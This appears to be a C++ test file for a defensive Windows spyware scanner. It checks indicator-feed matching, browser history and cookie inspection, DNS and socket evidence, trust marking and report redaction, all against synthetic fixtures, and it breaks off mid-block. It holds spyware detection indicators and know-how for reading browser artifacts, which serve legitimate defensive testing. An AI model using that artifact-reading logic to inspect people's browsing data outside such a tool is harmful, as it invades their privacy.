#include "app/database.hpp"
#include "app/scan_controller.hpp"
#include "app/cleanup_controller.hpp"
#include "app/docker_controller.hpp"
#include "app/dependency_controller.hpp"
#include "app/leftover_controller.hpp"
#include "app/package_controller.hpp"
#include "platform/dir_listing.hpp"
#include "platform/storage_walk.hpp"
#include "app/leftover_scan.hpp"
#include "platform/leftover_sources.hpp"
#include "app/duplicate_scan.hpp"
#include "app/workspace_migration.hpp"
#include "platform/collectors.hpp"
#include "platform/local_paths.hpp"
#include "response/response_service.hpp"
#include "response/removal_service.hpp"
#include "response/registry_backup.hpp"
#include "app/removal_controller.hpp"
#include "app/geo_store.hpp"
#include "platform/file_probe.hpp"
#include "platform/file_signature.hpp"
#include "app/investigation_controller.hpp"
#include "app/job_runner.hpp"
#include "app/elevation.hpp"
#include "app/schedule_controller.hpp"
#include "app/watch_controller.hpp"
#include "app/maintenance_controller.hpp"
#include "app/backup_controller.hpp"
#include <QHash>
#include <QDirIterator>
#include "app/startup_entry.hpp"
#include <memory>
#include <QEventLoop>
#include <QSettings>
#include <QTimer>
#include "app/report_store.hpp"
#include "platform/patterns.hpp"
#include <QRegularExpression>
#include <QTcpServer>
#include <QTcpSocket>
#include <QUdpSocket>
#include <QCoreApplication>
#include <QCryptographicHash>
#include <QDir>
#include <QFile>
#include <QJsonDocument>
#include <QElapsedTimer>
#include <QThread>
#include <QSet>
#include <QSysInfo>
#include <QTimeZone>
#include <QSqlError>
#include <QSqlQuery>
#include <QTemporaryDir>
#include <QUuid>
#include <algorithm>
#include <atomic>
#include <iostream>
#include <cstring>
#include <thread>
#ifdef Q_OS_WIN
#define NOMINMAX
#include <windows.h>
#include <winioctl.h>
#endif
namespace {
int failures = 0, checks = 0;
void check(bool value, const QString& label) {
    ++checks; if (!value) { ++failures; std::cerr << "FAIL: " << label.toStdString() << '\n'; }
}
void write(const QString& path, const QByteArray& data) {
    QDir().mkpath(QFileInfo(path).absolutePath()); QFile file(path);
    check(file.open(QIODevice::WriteOnly) && file.write(data) == data.size(), "Fixture write: " + path);
}
QString hash(const QByteArray& data) { return QString::fromLatin1(QCryptographicHash::hash(data, QCryptographicHash::Sha256).toHex()); }
QString uuid() { return QUuid::createUuid().toString(QUuid::WithoutBraces); }
struct Db {
    QString name = uuid(); QSqlDatabase db = QSqlDatabase::addDatabase("QSQLITE", name);
    explicit Db(const QString& path) { db.setDatabaseName(path); check(db.open(), db.lastError().text()); }
    ~Db() { db.close(); db = {}; QSqlDatabase::removeDatabase(name); }
    QVariant scalar(const QString& sql) { QSqlQuery q(db); check(q.exec(sql), q.lastError().text()); return q.next() ? q.value(0) : QVariant{}; }
    void exec(const QString& sql) { QSqlQuery q(db); check(q.exec(sql), q.lastError().text()); }
};
// Schedules (M20): a fake clock and fake job runner; nothing real is started or scheduled.
class FakeScheduleEnv final : public zeroday::ScheduleEnvironment {
public:
    qint64 now = 0;
    zeroday::FixedOffsetZone utc{0};
    zeroday::SystemState state{600, zeroday::Tri::yes, zeroday::Tri::no};
    qint64 nowMs() const override { return now; }
    const zeroday::TimeZoneRules& zone() const override { return utc; }
    zeroday::SystemState systemState() const override { return state; }
};
class FakeScheduleJobs final : public zeroday::ScheduleJobs {
public:
    QStringList started;
    QStringList targets;
    bool isBusy = false;
    bool accept = true;
    int counter = 0;
    QVariantMap startProfile(const QString& id, const QString& target) override {
        started.append(id); targets.append(target);
        if (!accept) return {{"ok", false}, {"message", "Local storage is unavailable"}};
        return {{"ok", true}, {"batch", QString("batch-%1").arg(++counter)}};
    }
    bool busy() const override { return isBusy; }
    QVariantList profiles() const override {
        return {QVariantMap{{"id", "quick"}, {"name", "Quick scan"}, {"checks", QStringList{"registry", "browser", "host"}}, {"needsTarget", false}},
                QVariantMap{{"id", "filesystem"}, {"name", "File system scan"}, {"checks", QStringList{"filesystem"}}, {"needsTarget", true}},
                QVariantMap{{"id", "mutating"}, {"name", "Bad"}, {"checks", QStringList{"registry", "quarantine"}}, {"needsTarget", false}}};
    }
};
class FakeStartupBackend final : public zeroday::StartupBackend {
public:
    bool present = false;
    QString stored;
    int writes = 0, erases = 0;
    bool failWrites = false;
    bool read(QString* command) const override { if (present && command) *command = stored; return present; }
    bool write(const QString& command, QString* error) override {
        if (failWrites) { *error = "denied"; return false; }
        ++writes; present = true; stored = command; return true;
    }
    bool erase(QString*) override { ++erases; present = false; stored.clear(); return true; }
};
qint64 utcMs(int y, int mo, int d, int h, int mi) { return QDateTime(QDate(y, mo, d), QTime(h, mi), QTimeZone::UTC).toMSecsSinceEpoch(); }
}
int main(int argc, char** argv) {
    QCoreApplication::setLibraryPaths({QStringLiteral(ZERODAY_TEST_PLUGIN_DIR)});
    QCoreApplication app(argc, argv);
    QTemporaryDir temp; check(temp.isValid(), "Temporary fixture directory"); const auto root = temp.path();
    // Keep preferences written by the tests in the fixture folder, never in the user's registry.
    QSettings::setDefaultFormat(QSettings::IniFormat);
    QSettings::setPath(QSettings::IniFormat, QSettings::UserScope, root + "/settings");
    QCoreApplication::setOrganizationName("ZeroDayScannerTests");
    QCoreApplication::setApplicationName("BackendFixtures");
    const auto feed = QByteArray("# as-of: 2026-11-07\nfixture.invalid\tcc\tprimary\tfixture-source\n203.0.113.42\tcandiru-ip\tsecondary\tfixture-source\n") +
        hash("synthetic sample").toUtf8() + "\tsample\tprimary\tfixture-source\n" +
        hash("synthetic driver").toUtf8() + "\tvuln-driver\tprimary\tfixture-source\n";
    zeroday::IndicatorStore indicators, published;
    check(published.load(), "Bundled feed: " + published.error());
    check(published.size() == 405, "All 405 pinned indicators");
    check(indicators.parse(feed), "Fixture feed");
    check(indicators.matchText("https://sub.fixture.invalid/path").size() == 1, "Subdomain matches");
    check(indicators.matchText("notfixture.invalid fixture.invalid.evil 203.0.113.420").isEmpty(), "Boundary lookalikes do not match");
    check(indicators.matchText("https://fixture.invalid:443/ 203.0.113.42").size() == 2, "IP and domain matching");
    check(indicators.matchHash(hash("synthetic driver"))->tier == "vuln-driver", "Driver provenance");
    zeroday::IndicatorStore invalid;
    check(!invalid.parse(feed + "bad row\n") && invalid.size() == 0, "Malformed feed fails closed");
    check(!zeroday::localPathProblem("//server/share/folder").isEmpty(), "Remote paths refused");
    check(!zeroday::localPathProblem("C:/file.txt:stream").isEmpty(), "Alternate streams refused");
    zeroday::GeoStore geo;
    check(geo.parse(R"({"version":1,"source":"Synthetic fixture only","records":[{"cidr":"8.8.0.0/16","latitude":10,"longitude":20,"label":"Broad fixture"},{"cidr":"8.8.8.8/32","latitude":30,"longitude":40,"label":"Specific fixture"},{"cidr":"10.0.0.0/8","latitude":50,"longitude":60,"label":"Must stay unmapped"}]})"), "Offline geo fixture parsed");
    check(geo.lookup("8.8.8.8").value("label") == "Specific fixture", "Most specific IP prefix wins");
    check(geo.lookup("10.0.0.1").isEmpty() && geo.lookup("::ffff:10.0.0.1").isEmpty() &&
        geo.lookup("203.0.113.42").isEmpty() && geo.lookup("2001:db8::1").isEmpty(), "Private/reserved IPs never mapped even when dataset supplies coordinates");
    check(geo.lookup("1.1.1.1").isEmpty(), "Unknown endpoint has no invented coordinates");
    check(!geo.parse(R"({"version":1,"source":"invalid","records":[{"cidr":"8.8.8.8/32","latitude":91,"longitude":0}]})"), "Invalid latitude refused");
    check(!zeroday::GeoStore::landPolygons().isEmpty(), "Bundled map outlines parse");
    const auto dbPath = root + "/database/test.sqlite";
    auto status = zeroday::initialize_database(dbPath); check(status.ready, "Schema: " + status.message);
    { Db db(dbPath); check(db.scalar("PRAGMA user_version").toInt() == 12, "Version 12");
      db.exec("INSERT INTO scans(id,started_utc,platform,mode,state,configuration_json) VALUES('old','2026-01-01','windows','custom','running','{}')"); }
    check(zeroday::initialize_database(dbPath).ready, "Migration idempotent");
    { Db db(dbPath); check(db.scalar("SELECT state FROM scans WHERE id='old'") == "interrupted", "Interrupted scan recovered"); }
    const auto v1Path = root + "/database/legacy.sqlite";
    { Db db(v1Path); QFile schema(":/storage/001_initial.sql"); check(schema.open(QIODevice::ReadOnly), "Legacy schema fixture");
      for (const auto& statement : QString::fromUtf8(schema.readAll()).split("-- statement-break", Qt::SkipEmptyParts)) db.exec(statement);
      db.exec("PRAGMA user_version=1");
      db.exec("INSERT INTO file_contents VALUES('" + hash("legacy bytes") + "',12,'2026-01-01','2026-01-01')"); }
    const auto upgraded = zeroday::initialize_database(v1Path);
    check(upgraded.ready, "Version 1 upgrades to 11");
    check(!upgraded.backup.isEmpty() && QFileInfo::exists(upgraded.backup), "Database backed up before migration");
    { Db backup(upgraded.backup); check(backup.scalar("PRAGMA user_version").toInt() == 1, "Backup keeps the old schema version"); }
    check(zeroday::initialize_database(v1Path).backup.isEmpty(), "No backup when no migration runs");
    {
        const auto programFiles = QDir::fromNativeSeparators(qEnvironmentVariable("ProgramFiles"));
        check(programFiles.isEmpty() || zeroday::runsFromProtectedFolder(programFiles + "/WinWarden"), "Program Files install is protected");
        check(programFiles.isEmpty() || !zeroday::runsFromProtectedFolder(programFiles + " Evil/WinWarden"), "Lookalike folder is not protected");
        check(!zeroday::runsFromProtectedFolder(root), "Temporary folder is not protected");
        check(!zeroday::currentAccount().isEmpty(), "Current Windows account is known");
    }
    { Db db(v1Path); check(db.scalar("SELECT count(*) FROM file_contents").toInt() == 1, "Migration preserves content history"); db.exec("PRAGMA user_version=999"); }
    check(!zeroday::initialize_database(v1Path).ready, "Future schema refused without downgrade");
    const auto files = root + "/files";
    write(root + "/fixture.tsv", feed);
    write(files + "/empty", ""); write(files + "/unicode-文件.txt", "plain bytes");
    write(files + "/invoice.pdf.exe", "synthetic sample"); write(files + "/driver.sys", "synthetic driver");
    write(files + "/sub/large.bin", QByteArray(3 * 1024 * 1024, 'x'));
#ifdef Q_OS_WIN
    const auto native = [](const QString& text) { return QDir::toNativeSeparators(text).toStdWString(); };
    check(CreateHardLinkW(native(files + "/same-content-link.bin").c_str(), native(files + "/sub/large.bin").c_str(), nullptr), "Hard-link fixture");
    write(files + "/locked.dat", "locked");
    HANDLE lock = CreateFileW(native(files + "/locked.dat").c_str(), GENERIC_READ, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    check(lock != INVALID_HANDLE_VALUE, "Locked fixture held");
#endif
    QVariantMap totals; QVariantList observed, findings; bool finished = false, failed = false;
    const auto scanId = uuid();
    zeroday::FileScanWorker worker(dbPath, scanId, files, root + "/fixture.tsv");
    QObject::connect(&worker, &zeroday::FileScanWorker::totalsChanged, [&](const QVariantMap& map, const QVariantList&) { totals = map; });
    QObject::connect(&worker, &zeroday::FileScanWorker::observationReady, [&](const QVariantMap& map) { observed.append(map); });
    QObject::connect(&worker, &zeroday::FileScanWorker::findingReady, [&](const QVariantMap& map) { findings.append(map); });
    QObject::connect(&worker, &zeroday::FileScanWorker::finished, [&](bool, bool error, const QString& message) { finished = true; failed = error; if (error) std::cerr << message.toStdString() << '\n'; });
    worker.run();
#ifdef Q_OS_WIN
    if (lock != INVALID_HANDLE_VALUE) CloseHandle(lock);
    check(totals.value("discovered").toInt() == 6, "Unique identities counted once including locked file");
    check(totals.value("failed").toInt() == 1, "Locked file is failure");
#else
    check(totals.value("discovered").toInt() == 5, "File counts");
#endif
    check(finished && !failed, "Worker finishes without DB failure");
    check(totals.value("hashed").toInt() == 5, "Zero-byte, Unicode and multi-chunk hashing");
    check(totals.value("discovered").toInt() == totals.value("completed").toInt() + totals.value("failed").toInt() + totals.value("skipped").toInt(), "Terminal counts reconcile");
    bool malicious = false, vulnerable = false, empty = false;
    for (const auto& value : findings) { const auto row = value.toMap();
        malicious |= row.value("sha256") == hash("synthetic sample") && row.value("verdict") == "known_malicious";
        vulnerable |= row.value("sha256") == hash("synthetic driver") && row.value("verdict") == "needs_review"; }
    for (const auto& value : observed) empty |= value.toMap().value("sha256") == hash("");
    check(malicious && vulnerable, "Samples and vulnerable drivers have distinct verdicts");
    check(empty, "Empty-file full hash");
    zeroday::FileScanWorker repeat(dbPath, uuid(), files, root + "/fixture.tsv"); int seen = 0;
    QObject::connect(&repeat, &zeroday::FileScanWorker::observationReady, [&](const QVariantMap& map) { if (map.value("history").toString().contains("Seen before", Qt::CaseInsensitive)) ++seen; });
    repeat.run(); check(seen >= 5, "Repeat hashes recognized");
    zeroday::FileScanWorker cancel(dbPath, uuid(), files, root + "/fixture.tsv"); bool cancelled = false;
    cancel.requestCancel();
    QObject::connect(&cancel, &zeroday::FileScanWorker::finished, [&](bool value, bool, const QString&) { cancelled = value; });
    cancel.run(); check(cancelled, "Cancellation recorded");
    zeroday::InvestigationController history(true, dbPath); history.loadScan(scanId);
    const auto savedFindings = history.report().value("findings").toList();
    check(savedFindings.size() >= 2, "Persisted findings loaded");
    if (!savedFindings.isEmpty()) {
        const auto id = savedFindings.first().toMap().value("id").toString();
        history.setIgnored(id, true); check(history.report().value("findings").toList().first().toMap().value("ignored").toBool(), "Ignore persisted");
        history.setIgnored(id, false); check(!history.report().value("findings").toList().first().toMap().value("ignored").toBool(), "Ignore reversible");
    }
    history.exportReport(QUrl::fromLocalFile(root + "/report.json")); check(QFileInfo::exists(root + "/report.json"), "Report export");
    {
        // HTML report (PLAN.md §22): built from the loaded scan on a worker thread.
        bool done = false, saved = false;
        QObject::connect(&history, &zeroday::InvestigationController::exportFinished, [&](bool ok, const QString&) { done = true; saved = ok; });
        auto exportHtml = [&](const QString& path, bool redact) {
            done = saved = false;
            history.exportHtmlReport(QUrl::fromLocalFile(path), redact);
            QElapsedTimer elapsed; elapsed.start();
            while (!done && elapsed.elapsed() < 30000) { QCoreApplication::processEvents(); QThread::msleep(1); }
            QFile file(path);
            return done && saved && file.open(QIODevice::ReadOnly) ? QString::fromUtf8(file.readAll()) : QString();
        };
        const auto html = exportHtml(root + "/report.html", false);
        check(html.startsWith("<!DOCTYPE html>") && html.contains("default-src 'none'"), "HTML report saved with a strict CSP");
        check(!html.contains("<script", Qt::CaseInsensitive) && !html.contains("http:", Qt::CaseInsensitive) && !html.contains("https:", Qt::CaseInsensitive), "HTML report has no scripts or web references");
        check(html.contains(QDir::toNativeSeparators(files + "/invoice.pdf.exe").toHtmlEscaped()), "HTML report shows the complete path");
        check(html.contains("First seen (UTC)") && html.contains("Hashed (SHA-256)") && html.contains("File types"), "HTML report includes history and totals");
        check(html.contains("Local drives") && html.contains("Processor"), "HTML report includes system details");
        const auto redacted = exportHtml(root + "/report-redacted.html", true);
        const auto user = qEnvironmentVariable("USERNAME", qEnvironmentVariable("USER"));
        const auto host = QSysInfo::machineHostName();
        const QRegularExpression word(QStringLiteral("(?<![A-Za-z0-9])(%1|%2)(?![A-Za-z0-9])")
            .arg(QRegularExpression::escape(user.isEmpty() ? QStringLiteral("\x01") : user), QRegularExpression::escape(host)),
            QRegularExpression::CaseInsensitiveOption);
        check(!redacted.isEmpty() && !word.match(redacted).hasMatch(), "Redacted HTML report hides user and computer names");
        history.exportHtmlReport(QUrl(QStringLiteral("https://example.invalid/report.html")), false);
        check(!history.status().contains("saved"), "HTML report refuses non-local destinations");
    }
    history.lookupHash(hash("synthetic sample"));
    check(history.contentHistory().value("observations").toInt() == 2, "Hash detail shows recurrence count");
    {
        // "Mark as safe": exact-content trust, published-indicator override, export/import, revoke.
        const auto trustFiles = root + "/trust-files";
        write(trustFiles + "/report.doc.exe", "benign heuristic fixture");
        write(trustFiles + "/copy/report2.pdf.exe", "benign heuristic fixture");
        write(trustFiles + "/Windows.Data.Pdf.dll", "dotted windows-style name");
        write(trustFiles + "/invoice.pdf.exe", "synthetic sample");
        auto scanTrustFixture = [&](const QString& id) {
            QVariantList rows;
            zeroday::FileScanWorker scan(dbPath, id, trustFiles, root + "/fixture.tsv");
            QObject::connect(&scan, &zeroday::FileScanWorker::findingReady, [&](const QVariantMap& map) { rows.append(map); });
            scan.run();
            return rows;
        };
        const auto firstScan = uuid();
        const auto first = scanTrustFixture(firstScan);
        // Fixtures live under %TEMP%, so the DLL may still meet the separate temp-executable rule.
        bool dottedDoubleExtension = false; int doubleExtension = 0, published = 0;
        for (const auto& value : first) {
            const auto row = value.toMap();
            const bool isDouble = row.value("rule") == "double-extension-executable-or-script";
            dottedDoubleExtension |= isDouble && row.value("path").toString().endsWith("Windows.Data.Pdf.dll");
            doubleExtension += isDouble;
            published += row.value("rule") == "published-sample-hash";
        }
        check(!dottedDoubleExtension, "Dotted Windows-style DLL name is not a double-extension finding");
        check(doubleExtension == 2 && published == 1, "Two double-extension findings and one published match in trust fixture");
        zeroday::InvestigationController trust(true, dbPath);
        trust.loadScan(firstScan);
        QString heuristicId, publishedId;
        for (const auto& value : trust.report().value("findings").toList()) {
            const auto row = value.toMap();
            if (row.value("location").toString().endsWith("/report.doc.exe")) heuristicId = row.value("id").toString();
            if (row.value("location").toString().endsWith("/invoice.pdf.exe")) publishedId = row.value("id").toString();
        }
        check(!heuristicId.isEmpty() && !publishedId.isEmpty(), "Trust fixture findings saved");
        check(trust.trustFindings({heuristicId}, QString(501, 'x')).value("trusted").toInt() == 0, "Over-long trust note refused");
        const auto result = trust.trustFindings({heuristicId, publishedId}, "Checked synthetic fixture");
        check(result.value("trusted").toInt() == 1 && result.value("skipped").toList().size() == 1,
              "Published indicator match cannot be marked safe");
        check(trust.trustedContent().size() == 1, "One trusted content hash");
        int trustedRows = 0; bool publishedTrusted = false;
        for (const auto& value : trust.report().value("findings").toList()) {
            const auto row = value.toMap();
            trustedRows += row.value("trusted").toBool();
            publishedTrusted |= row.value("verdict") == "known_malicious" && row.value("trusted").toBool();
        }
        check(trustedRows == 2 && !publishedTrusted, "Trust covers every path with the same bytes, never the indicator match");
        const auto second = scanTrustFixture(uuid());
        int trustedInRescan = 0; bool rescanPublishedTrusted = false;
        for (const auto& value : second) {
            const auto row = value.toMap();
            trustedInRescan += row.value("trusted").toBool();
            rescanPublishedTrusted |= row.value("verdict") == "known_malicious" && row.value("trusted").toBool();
        }
        check(second.size() == first.size() && trustedInRescan == 2 && !rescanPublishedTrusted, "Rescan records trusted findings as Trusted");
        trust.exportTrust(QUrl::fromLocalFile(root + "/trusted.json"));
        check(QFileInfo::exists(root + "/trusted.json"), "Trusted list export");
        check(trust.revokeTrust(hash("benign heuristic fixture")) && trust.trustedContent().isEmpty(), "Trust revocable");
        { Db db(dbPath); check(db.scalar("SELECT count(*) FROM trusted_content WHERE revoked_utc IS NOT NULL").toInt() == 1, "Revocation keeps history"); }
        trust.importTrust(QUrl::fromLocalFile(root + "/trusted.json"));
        check(trust.trustedContent().size() == 1, "Trusted list import round-trip");
        write(root + "/bad-trust.json", R"({"format":"other","version":1,"entries":[]})");
        trust.importTrust(QUrl::fromLocalFile(root + "/bad-trust.json"));
        check(trust.trustedContent().size() == 1, "Foreign trust file refused without changes");
        write(trustFiles + "/report.doc.exe", "benign heuristic fixture, changed");
        bool changedTrusted = false;
        for (const auto& value : scanTrustFixture(uuid())) {
            const auto row = value.toMap();
            if (row.value("path").toString().endsWith("/report.doc.exe")) changedTrusted = row.value("trusted").toBool();
        }
        check(!changedTrusted, "Changed content is not covered by earlier trust");
    }
#ifdef Q_OS_WIN
    {
        // Read-only signature checks; no system file is modified.
        const auto kernel = zeroday::verifyFileSignature("C:/Windows/System32/kernel32.dll");
        check(kernel.valid && zeroday::isMicrosoftSigned(kernel), "Microsoft signature (embedded or catalog): " + kernel.detail + " " + kernel.signer);
        const auto unsignedFile = zeroday::verifyFileSignature(root + "/trusted.json");
        check(!unsignedFile.valid && !zeroday::isMicrosoftSigned(unsignedFile), "Unsigned fixture is not trusted");
    }
#endif
    const auto profile = root + "/profile"; QDir().mkpath(profile + "/Network");
    { Db db(profile + "/History"); db.exec("CREATE TABLE urls(url TEXT,visit_count INTEGER,last_visit_time INTEGER)");
      db.exec("INSERT INTO urls VALUES('https://fixture.invalid/page',1,13300000000000000),('https://clean.invalid/fixture.invalid',1,13300000000000000),('https://notfixture.invalid/',1,0)"); }
    { Db db(profile + "/Network/Cookies"); db.exec("CREATE TABLE cookies(host_key TEXT,last_access_utc INTEGER,creation_utc INTEGER,encrypted_value BLOB)");
      db.exec("INSERT INTO cookies VALUES('.fixture.invalid',13300000000000000,13300000000000000,'SECRET_COOKIE_NOT_TO_READ')"); }
    write(profile + "/Local Storage/fixture", "A reference to fixture.invalid");
    write(profile + "/Network/TransportSecurity", R"({"sts":[{"host":"kzzDeyVVUPOvHTdWa3LUEL62+7UYKSGJo5DiIYqCZcg=","sts_observed":1700000000}]})");
    write(profile + "/Network/Network Persistent State", R"({"net":{"http_server_properties":{"servers":[{"server":"https://fixture.invalid:443"},{"server":"https://clean.invalid/fixture.invalid"}],"broken_alternative_services":[{"host":"fixture.invalid"}]}}})");
    std::atomic_bool stop{false}; auto progress = [](const QString&) {};
    auto browser = zeroday::collectBrowsers(indicators, stop, progress, {QVariantMap{{"path", profile}, {"name", "Synthetic Chrome"}, {"firefox", false}}});
    check(!QJsonDocument::fromVariant(browser).toJson().contains("SECRET_COOKIE_NOT_TO_READ"), "No cookie secrets in report");
    check(browser.value("findings").toList().size() >= 3, "History, cookies and storage matches");
    bool reference = false, contact = false;
    for (const auto& value : browser.value("findings").toList()) { reference |= value.toMap().value("evidence") == "referenced"; contact |= value.toMap().value("evidence") == "contacted"; }
    check(reference && contact, "References and contacts distinguished");
    bool hsts = false;
    for (const auto& value : browser.value("findings").toList()) hsts |= value.toMap().value("location").toString().endsWith("/TransportSecurity") && value.toMap().value("evidence") == "contacted";
    check(hsts, "Chromium HSTS exact fingerprint matched against independent expected value");
    int connectedOrigins = 0, attemptedOrigins = 0;
    for (const auto& value : browser.value("findings").toList()) {
        const auto row = value.toMap();
        if (row.value("location").toString().endsWith("Network Persistent State")) {
            connectedOrigins += row.value("evidence") == "contacted";
            attemptedOrigins += row.value("evidence") == "attempted";
        }
    }
    check(connectedOrigins == 1 && attemptedOrigins == 1, "Parsed origin hosts contact; broken service only attempted; path-only indicator ignored");
    const auto firefoxRoot = root + "/firefox", firefoxCache = root + "/separate-cache";
    write(firefoxRoot + "/SiteSecurityServiceState.txt", "fixture.invalid:HSTS\t0\t123\n");
    write(firefoxCache + "/cache2/entries/synthetic", "Stored reference to fixture.invalid");
    const auto firefox = zeroday::collectBrowsers(indicators, stop, progress, {QVariantMap{{"path", firefoxRoot}, {"cachePath", firefoxCache}, {"name", "Synthetic Firefox"}, {"firefox", true}}});
    bool separateCache = false;
    for (const auto& value : firefox.value("findings").toList()) separateCache |= value.toMap().value("location").toString().startsWith(firefoxCache) && value.toMap().value("evidence") == "referenced";
    check(separateCache, "Firefox separate local cache discovered without reading user profiles");
    write(profile + "/History", "corrupt SQLite fixture");
    browser = zeroday::collectBrowsers(indicators, stop, progress, {QVariantMap{{"path", profile}, {"name", "Synthetic Chrome"}}});
    bool gap = false;
    for (const auto& value : browser.value("coverage").toList()) gap |= value.toMap().value("state") == "failed";
    check(gap, "Corrupt browser DB visible gap");
    {
        // A browser that is open locks its History database. Like upstream's copy_locked(), a
        // private snapshot is read and then deleted (owner's PC, 2026-12-11: Chrome Profile 1 failed).
        const auto lockedProfile = root + "/locked-profile";
        QDir().mkpath(lockedProfile);
        { Db db(lockedProfile + "/History"); db.exec("CREATE TABLE urls(url TEXT,visit_count INTEGER,last_visit_time INTEGER)");
          db.exec("INSERT INTO urls VALUES('https://fixture.invalid/locked',1,13300000000000000)"); }
        Db holder(lockedProfile + "/History");
        holder.exec("PRAGMA locking_mode=EXCLUSIVE");
        holder.exec("BEGIN EXCLUSIVE");
        const auto before = QDir(QDir::tempPath()).entryList({"winwarden-snapshot-*"}, QDir::Dirs | QDir::NoDotAndDotDot).size();
        const auto locked = zeroday::collectBrowsers(indicators, stop, progress, {QVariantMap{{"path", lockedProfile}, {"name", "Locked Chrome"}}});
        bool historyRead = false, noted = false;
        for (const auto& value : locked.value("coverage").toList()) {
            const auto row = value.toMap();
            if (!row.value("check").toString().endsWith("/History")) continue;
            historyRead = row.value("state") == "completed";
            noted = row.value("reason").toString().contains("temporary copy was read and deleted");
        }
        bool found = false;
        for (const auto& value : locked.value("findings").toList())
            found |= value.toMap().value("location").toString() == lockedProfile + "/History";
        check(historyRead && noted, "A locked browser database is read from a snapshot and says so");
        check(found, "Indicator found through the snapshot; the finding names the live file");
        check(QDir(QDir::tempPath()).entryList({"winwarden-snapshot-*"}, QDir::Dirs | QDir::NoDotAndDotDot).size() == before,
              "No snapshot copy is left in the temporary folder");
        holder.exec("COMMIT");
    }
    write(root + "/hosts", "127.0.0.1 fixture.invalid\n203.0.113.1 sub.fixture.invalid\n# fixture.invalid\n");
    const auto host = zeroday::collectHosts(indicators, stop, progress, root + "/hosts",
        R"([{"Entry":"fixture.invalid","Name":"fixture.invalid","Data":"203.0.113.1"},{"Entry":"blocked.fixture.invalid","Data":"0.0.0.0"}])");
    QSet<QString> grades;
    for (const auto& value : host.value("findings").toList()) grades.insert(value.toMap().value("evidence").toString());
    check(!grades.contains("referenced") && grades.contains("configured") && grades.contains("dns-record") &&
        host.value("findings").toList().size() == 2 && host.value("dnsProtectiveEntries").toInt() == 1, "Protective hosts/cache blocks do not produce findings");
    const QStringList events{R"(<Event><System><TimeCreated SystemTime="2026-11-07T00:00:00Z"/></System><EventData><Data Name="QueryName">fixture.invalid</Data><Data Name="QueryStatus">9003</Data></EventData></Event>)", "<broken"};
    const auto eventReport = zeroday::collectDnsEvents(indicators, stop, progress, &events);
    const auto driverProbe = zeroday::probeLocalFile(files + "/driver.sys", stop);
    check(driverProbe.value("sha256") == hash("synthetic driver") && !driverProbe.value("signature").toString().isEmpty(), "Read-only target fingerprint and offline signature metadata");
    const auto driverReport = zeroday::collectHosts(indicators, stop, progress, root + "/hosts", "[]", files + "/driver.sys");
    bool driverReview = false;
    for (const auto& item : driverReport.value("findings").toList()) driverReview |= item.toMap().value("fileSha256") == hash("synthetic driver") && item.toMap().value("verdict") == "needs_review";
    check(driverReview, "Known driver path preserves legitimate vulnerable-driver distinction");
    auto savedDriver = driverReport;
    auto refusedReport = driverReport;
    { Db db(dbPath); db.exec("CREATE TRIGGER refuse_report BEFORE INSERT ON investigation_reports BEGIN SELECT RAISE(ABORT,'synthetic storage failure'); END"); }
    check(!zeroday::persistInvestigationReport(dbPath, &refusedReport, "2026-11-07T00:00:00Z", "fixture-date").isEmpty(), "Report write failure surfaced");
    check(!refusedReport.contains("id") && refusedReport == driverReport, "Failed transaction cannot publish saved IDs or mutate report");
    { Db db(dbPath); check(db.scalar("SELECT count(*) FROM scans WHERE started_utc='2026-11-07T00:00:00Z'").toInt() == 0, "Failed report transaction rolled back scan and findings"); db.exec("DROP TRIGGER refuse_report"); }
    check(zeroday::persistInvestigationReport(dbPath, &savedDriver, "2026-11-07T00:00:00Z", "fixture-date").isEmpty(), "Host file report stored atomically");
    history.loadScan(savedDriver.value("id").toString());
    bool actionableDriver = false;
    for (const auto& item : history.report().value("findings").toList()) actionableDriver |= item.toMap().value("artifactKind") == "local_file" && item.toMap().value("sha256") == hash("synthetic driver");
    check(actionableDriver, "Host hash finding links to a verified physical-file observation");
    check(eventReport.value("findings").toList().size() == 1 && eventReport.value("findings").toList().first().toMap().value("evidence") == "dns-record", "DNS event is not proof of endpoint contact");
    check(eventReport.value("coverage").toList().first().toMap().value("state") == "partial", "Malformed historical event is a coverage gap");
    const QVariantList sockets{
        QVariantMap{{"remoteAddress", "203.0.113.42"}, {"remote", "203.0.113.42:443"}, {"pid", "42"}, {"state", "established"}},
        QVariantMap{{"remoteAddress", "203.0.113.42"}, {"remote", "203.0.113.42:80"}, {"pid", "43"}, {"state", "syn_sent"}},
        QVariantMap{{"remoteAddress", "0.0.0.0"}, {"remote", "0.0.0.0:0"}, {"pid", "44"}, {"state", "listening"}},
        QVariantMap{{"remoteAddress", "203.0.113.43"}, {"remote", "203.0.113.43:443"}, {"pid", "45"}, {"state", "established"}}
    };
    const auto network = zeroday::collectNetwork(indicators, stop, progress, &sockets);
    check(network.value("observations").toList().size() == 4 && network.value("findings").toList().size() == 2, "Sockets remain observations unless an exact published IP matches");
    check(network.value("findings").toList().first().toMap().value("evidence") == "contacted" &&
        network.value("findings").toList().last().toMap().value("evidence") == "attempted", "TCP established and SYN evidence differs");
    auto persistedNetwork = network;
    auto socketRows = persistedNetwork.value("observations").toList();
    for (auto& item : socketRows) {
        auto row = item.toMap();
        row["protocol"] = "TCP"; row["family"] = 4; row["kind"] = row.value("state") == "listening" ? "listener" : "connection";
        row["localAddress"] = "127.0.0.1"; row["localPort"] = 50000; row["remotePort"] = 443;
        row["processStarted"] = "2026-11-07T00:00:00Z"; row["process"] = "C:/Synthetic/process.exe";
        row["observed"] = "2026-11-07T00:00:00Z"; row["visibility"] = "Synthetic provider fixture";
        item = row;
    }
    persistedNetwork["observations"] = socketRows;
    check(zeroday::persistInvestigationReport(dbPath, &persistedNetwork, "2026-11-07T00:00:00Z", "fixture-date").isEmpty(), "Network report and socket evidence stored");
    if (zeroday::patternEngineAvailable()) {
        QFile rule(":/patterns/win_devilstongue_auto.yar"); check(rule.open(QIODevice::ReadOnly), "Bundled pattern fixture source");
        const auto text = QString::fromUtf8(rule.readAll());
        QRegularExpression sequences(R"(\$sequence_\d+\s*=\s*\{([^}]+)\})");
        auto at = sequences.globalMatch(text); QByteArray six, seven;
        for (int i = 0; i < 7 && at.hasNext(); ++i) {
            const auto hex = at.next().captured(1).replace('?', '0').remove(QRegularExpression("\\s+"));
            seven.append(QByteArray::fromHex(hex.toLatin1())); seven.append(QByteArray(64, '\0'));
            if (i == 5) six = seven;
        }
        const auto patternRoot = root + "/patterns";
        write(patternRoot + "/match.fixture", seven); write(patternRoot + "/six.fixture", six);
        write(patternRoot + "/clean.txt", "ordinary synthetic text");
